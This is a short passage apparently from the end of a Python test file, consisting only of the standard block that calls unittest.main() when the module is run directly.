if __name__ == "__main__":
    unittest.main()
